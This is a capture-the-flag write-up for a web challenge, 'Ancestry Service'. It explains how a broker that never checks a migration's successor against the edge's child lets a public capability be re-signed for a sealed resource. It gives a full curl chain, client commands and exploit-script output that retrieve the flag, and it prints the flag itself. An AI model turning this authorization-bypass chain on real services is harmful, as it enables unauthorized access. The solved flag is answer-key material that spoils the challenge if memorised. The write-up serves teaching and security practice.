# Ancestry Service — Solution

| | |
|---|---|
| **Category** | Web |
| **Points** | 1000 |
| **Type** | DynamicContainer (isolated HTTP/JSON service) |
| **Status** | ✅ Solved on the live team instance |
| **Files** | `pcc-231-ancestry-service/protocol.json`, `architecture.md`, `client.py`; solver: `exploit.py` |

## Flag

```
TAS{6E761C30508D1395F63EC77AAEEEA21B0D68B0B366D664A65DBF6F40D97C55BF}
```

The instance returned exactly this string as `{"record": "TAS{...}"}`. The README advertises `PCC{64 uppercase hex}`. The 64-character uppercase hex body matches that format, but the server used the prefix `TAS`. Submit the string exactly as the server returned it.

---

## Vulnerability / Concept

The service models four separate components:

| Component | Endpoint | Job |
|---|---|---|
| Revision registry | `GET /revisions`, `POST /grant` | Publishes the revision graph and issues a capability for the public revision |
| Migration broker | `POST /migrate` | Moves a capability across **one edge** of the graph (parent → child) |
| Evidence reviewer | `POST /audit`, `POST /review` | Audits a capability and signs an approval |
| Recovery consumer | `POST /recover` | Exchanges a signed approval for a document |

Every token looks like `base64url(JSON payload) + "." + 64-hex HMAC`. The HMAC means you cannot forge a token yourself, but you can get the server to sign a payload that you control.

**The bug is a missing check in `/migrate`.** `architecture.md` says that *"imported successor revisions must be connected to the authenticated parent."* The broker checks that:
- the edge ID exists (a made-up edge returns `request rejected`), and
- the grant's current revision equals the edge's **parent**,

but it **never checks that the requested `successor` equals the edge's `child`.** It re-signs the grant using the successor you supply, then fills in that revision's resource from the registry. Any edge that starts at your current revision therefore lets you jump to **any** revision, including `revision-129`, which holds `sealed-original` and is not the child of any edge.

The recovery consumer has a second, smaller weakness. The signed review we obtained says `"evidence":"public-object"`, yet `/recover` accepted it for `"resource":"sealed-original"`. The consumer does not tie the review to the resource it releases.

---

## Step-by-step Procedure

### 0. Reach the instance

Start the container in the BURAQ UI and copy the instance **entry** ID. Then open a local TCP→WebSocket tunnel with the team helper:

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 7311
# every command below uses:
BASE=http://127.0.0.1:7311
```

`GET /` returns a JSON banner with `"name": "Ancestry Service"`, which confirms you are connected to the right service.

### 1. Map the revision graph: `GET /revisions`

```bash
curl -s $BASE/revisions
```

Observed response (abridged):

```json
{
  "edges": [
    {"id": "e000", "parent": "public-0",   "child": "revision-1",   "action": "audit"},
    {"id": "e001", "parent": "public-1",   "child": "revision-2",   "action": "read"},
    "...",
    {"id": "e017", "parent": "public-17",  "child": "revision-18",  "action": "..."},
    "...",
    {"id": "e127", "parent": "public-127", "child": "revision-128", "action": "read"}
  ],
  "resources": {"revision-18": "public-object", "revision-129": "sealed-original"},
  "public": "public-17"
}
```

What this tells you:
- The public entry point is `public-17`. `/grant` refuses every other revision; `public-0` and `revision-129` both return `request rejected`.
- The only edge that starts at `public-17` is **`e017`**, and its honest child is `revision-18` (`public-object`).
- The target `sealed-original` is at **`revision-129`**. Every edge has the form `public-N → revision-(N+1)`, so no edge leads to `revision-129` and an honest walk can never reach it.

### 2. Get the public capability: `POST /grant`

```bash
curl -s -X POST $BASE/grant -H 'Content-Type: application/json' \
     -d '{"revision":"public-17"}'
# {"grant": "eyJhY3Rpb24iOiJyZWFkIiwicmVzb3VyY2UiOiJwdWJsaWMtb2JqZWN0IiwicmV2aXNpb24iOiJwdWJsaWMtMTcifQ.2de892cb..."}
```

The decoded payload is `{"action":"read","resource":"public-object","revision":"public-17"}`.

### 3. Migrate with a forged successor: `POST /migrate` (the exploit)

Use the real edge `e017`, whose parent matches our grant, but set `successor` to `revision-129`:

```bash
curl -s -X POST $BASE/migrate -H 'Content-Type: application/json' \
     -d '{"grant":"<GRANT>","edge":"e017","successor":"revision-129"}'
```

Observed decoded payloads:

| Request | New grant payload |
|---|---|
| `successor: "revision-18"` (honest) | `{"action":"audit","resource":"public-object","revision":"revision-18"}` |
| `successor: "revision-129"` (**exploit**) | `{"action":"audit","resource":"sealed-original","revision":"revision-129"}` |
| `edge: "<made-up id>"` | `{"error":"request rejected"}` |

The server signed a capability for `sealed-original`. The migrated grant also carries `action: audit`, which is the action the next step needs.

### 4. Audit the forged capability: `POST /audit`

```bash
curl -s -X POST $BASE/audit -H 'Content-Type: application/json' \
     -d '{"grant":"<GRANT2>"}'
# {"digest": "3600d6333c6b6558bedddd5b3da6ec0ab3b5e88f1c35044b", "evidence": "public-object"}
```

The digest is different on every instance.

### 5. Get a signed review: `POST /review`

```bash
curl -s -X POST $BASE/review -H 'Content-Type: application/json' \
     -d '{"grant":"<GRANT2>","digest":"<DIGEST>"}'
# {"review": "eyJhcHByb3ZlZCI6dHJ1ZSwi...<hmac>"}
```

The decoded review is `{"approved":true,"digest":"3600d633...","evidence":"public-object"}`.

### 6. Recover the sealed original: `POST /recover`

```bash
curl -s -X POST $BASE/recover -H 'Content-Type: application/json' \
     -d '{"review":"<REVIEW>","resource":"sealed-original"}'
# {"record": "TAS{6E761C30508D1395F63EC77AAEEEA21B0D68B0B366D664A65DBF6F40D97C55BF}"}
```

---

## Key Insight

The graph is only a **picture**. The broker checks the half of the edge that you **already own** (parent = your current revision) and trusts the half you **want** (`successor`). One real edge out of `public-17` is enough to land on any revision. The broker then signs a capability for `sealed-original` itself, so the rest of the pipeline (audit → review → recover) treats it as legitimate.

---

## Payload / Commands

### Full curl chain (bash + jq)

```bash
BASE=http://127.0.0.1:7311
H='Content-Type: application/json'

GRANT=$(curl -s -X POST $BASE/grant   -H "$H" -d '{"revision":"public-17"}' | jq -r .grant)
GRANT2=$(curl -s -X POST $BASE/migrate -H "$H" \
          -d "{\"grant\":\"$GRANT\",\"edge\":\"e017\",\"successor\":\"revision-129\"}" | jq -r .grant)
DIGEST=$(curl -s -X POST $BASE/audit  -H "$H" -d "{\"grant\":\"$GRANT2\"}" | jq -r .digest)
REVIEW=$(curl -s -X POST $BASE/review -H "$H" \
          -d "{\"grant\":\"$GRANT2\",\"digest\":\"$DIGEST\"}" | jq -r .review)
curl -s -X POST $BASE/recover -H "$H" -d "{\"review\":\"$REVIEW\",\"resource\":\"sealed-original\"}"
```

### Decode any token payload

```bash
python -c "import base64,sys;p=sys.argv[1].split('.')[0];print(base64.urlsafe_b64decode(p+'='*(-len(p)%4)).decode())" "$GRANT2"
# {"action":"audit","resource":"sealed-original","revision":"revision-129"}
```

### Using the supplied public client

```bash
cd pcc-231-ancestry-service
python client.py $BASE /revisions
python client.py $BASE /grant   '{"revision":"public-17"}'
python client.py $BASE /migrate '{"grant":"<GRANT>","edge":"e017","successor":"revision-129"}'
python client.py $BASE /audit   '{"grant":"<GRANT2>"}'
python client.py $BASE /review  '{"grant":"<GRANT2>","digest":"<DIGEST>"}'
python client.py $BASE /recover '{"review":"<REVIEW>","resource":"sealed-original"}'
```

### One-shot solver

`exploit.py` reads the graph, finds the public revision, its outgoing edge and the revision that holds `sealed-original`, then runs steps 2–6:

```bash
python exploit.py http://127.0.0.1:7311
# [*] Public: public-17, target: revision-129, edge: e017 (public-17→revision-18)
# [*] Migrated to revision-129 (bypassed edge child validation)
# [*] Audit digest: 3600d6333c6b6558bedddd5b3da6ec0ab3b5e88f1c35044b
# [+] Flag: TAS{6E761C30508D1395F63EC77AAEEEA21B0D68B0B366D664A65DBF6F40D97C55BF}
```

---

## Verification

1. **Control test.** Repeat step 3 with `successor: "revision-18"`. The grant comes back with `resource: public-object`. Only the forged successor yields `sealed-original`, so the missing child check is the whole bug.
2. **Decode before you spend it.** The migrated grant must decode to `"resource":"sealed-original","revision":"revision-129"`.
3. **Format check.** The recovered record has a 64-character uppercase hex body:
   ```bash
   echo 'TAS{6E761C30508D1395F63EC77AAEEEA21B0D68B0B366D664A65DBF6F40D97C55BF}' | grep -E '^[A-Z]{3}\{[0-9A-F]{64}\}$'
   ```
4. **Reproducibility.** The manual curl chain and `exploit.py` were both run against the same instance and returned the same record.
